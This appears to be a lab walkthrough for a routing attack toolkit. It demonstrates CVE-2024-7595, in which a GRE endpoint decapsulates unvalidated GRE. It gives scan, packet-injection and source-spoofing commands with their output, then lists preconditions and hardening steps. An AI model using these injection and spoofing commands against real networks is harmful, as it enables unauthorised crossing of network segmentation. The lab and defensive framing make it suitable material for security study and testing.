# GRE tunnel-injection walkthrough

Prove that a GRE tunnel endpoint decapsulates **unvalidated** GRE and routes the
inner packet into the network behind it (CVE-2024-7595 / CERT/CC VU#199397), then
inject into that network from a host that is **not** the tunnel peer.

## Topology

```
  site A behind r1                         site B behind r2 (victim)
   hostA 10.10.10.11                         hostB 10.20.20.11
      |                                          |
     r1 (FRR) --- underlay 172.31.31.0/24 --- r2 (FRR)
      |        GRE tun0 10.0.0.1 <-> .2            |
      |             OSPF over the tunnel           |
      +------------------ sw (L2) -----------------+
                           |
                     attacker 172.31.31.66  (on the underlay, not the peer)
```

`r1` and `r2` are a legitimate site-to-site pair: a GRE tunnel (`tun0`) over the
`172.31.31.0/24` underlay, OSPF riding the tunnel so the two sites reach each
other. The attacker sits on the underlay but is **not** `r1` — it has no tunnel.

The vulnerability is on `r2`: like the devices in CVE-2024-7595 it has the
catch-all `gre0` fallback up and forwarding on, so it decapsulates GRE from **any**
source (not just its peer `r1`) and routes the inner packet onward.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh          # loads host GRE modules, deploys the lab
```

Baseline — the legitimate tunnel works:

```bash
sudo docker exec clab-routopsygre-r1 vtysh -c 'show ip ospf neighbor'   # 2.2.2.2 Full
sudo docker exec clab-routopsygre-hostA ping -c2 10.20.20.11            # A -> B over the tunnel
```

## Scan — does r2 decapsulate unvalidated GRE?

```bash
sudo docker exec clab-routopsygre-attacker \
  routopsy --gre-scan 172.31.31.2 --interface eth1 --gre-overlay 10.20.20.0/24 --scan-timeout 3
```

The attacker wraps an ICMP echo in GRE to `r2`, with the **inner source set to its
own address** and the inner destination a host in site B. If `r2` decapsulates and
routes, the echo reply comes back to the attacker **un-encapsulated** — the proof:

```
[+]172.31.31.2 decapsulated our GRE - 10.20.20.1 replied

[+]172.31.31.2 decapsulates unvalidated GRE (CVE-2024-7595):
    inner target 10.20.20.1 -> 10.20.20.1 answered (no key)
    => you can inject inner packets into the network behind 172.31.31.2.
```

`--gre-overlay` probes the likely hosts (`.1`/`.254`) of the subnet behind the
endpoint. With zero knowledge you can omit it — Routopsy then probes the endpoint
IP itself — or point `--gre-inner-target` at a single internal IP. For a keyed
endpoint (RFC 2890), pass `--gre-key` (Routopsy tries no-key first, then each key).

## Inject into the far network (`--gre-inject`)

Because `r2` decapsulates from a non-peer source, the attacker can inject any inner
packet into site B. With your own address as the inner source it round-trips — a
live foothold you can confirm with `--gre-listen`:

```bash
sudo docker exec clab-routopsygre-attacker \
  routopsy --gre-inject 172.31.31.2 --interface eth1 \
           --gre-inner-target 10.20.20.11 --gre-count 3 --gre-listen 3
# [+]Live foothold: 10.20.20.11 replied (3 reply/replies) -> 172.31.31.2
#    decapsulates and routes your traffic inward.
```

With `--gre-spoof-src` you forge a **trusted internal** source — the packet appears
inside site B to originate from a host the segment trusts (one-way; replies route
to the forged address, not to you):

```bash
# Watch inside site B:
sudo docker exec clab-routopsygre-hostB tcpdump -ni eth1 icmp &

sudo docker exec clab-routopsygre-attacker \
  routopsy --gre-inject 172.31.31.2 --interface eth1 \
           --gre-inner-target 10.20.20.11 --gre-spoof-src 10.0.0.9
```

hostB — inside a segment the attacker cannot route to — logs
`10.0.0.9 > 10.20.20.11: ICMP echo request`. Segmentation crossed with a crafted
frame, sourced from a spoofed internal address.

This is the access primitive the rest of the GRE track builds on: the next phase
brings up a kernel GRE netdev so routopsy's `--scan`/`--attack` engine peers
OSPF/BGP over the tunnel (`--gre-connect`).

```bash
./destroy.sh
```

## Preconditions (why a real endpoint may resist)

- You need IP reachability to the endpoint's GRE address.
- The endpoint must decapsulate without validating the tunnel source — the
  CVE-2024-7595 behaviour. A strict point-to-point tunnel bound to a specific
  `remote` peer rejects a third-party source; the permissive/mGRE/fallback
  configurations (and many hardware implementations) do not.
- If the endpoint requires a GRE key, you must supply or guess it.

## Hardening

- Bind GRE tunnels to a specific peer and **drop GRE from any other source**
  (per-tunnel source checks; disable the catch-all `gre0`/`gretap0` fallback).
- Filter IP protocol 47 at the perimeter to only the known tunnel peers.
- Prefer authenticated/encrypted tunnels (IPsec-protected GRE) over bare GRE;
  a GRE key is **not** authentication.
- Enable reverse-path filtering so spoofed inner sources are dropped.

> Only probe and inject into GRE endpoints you are authorised to test.
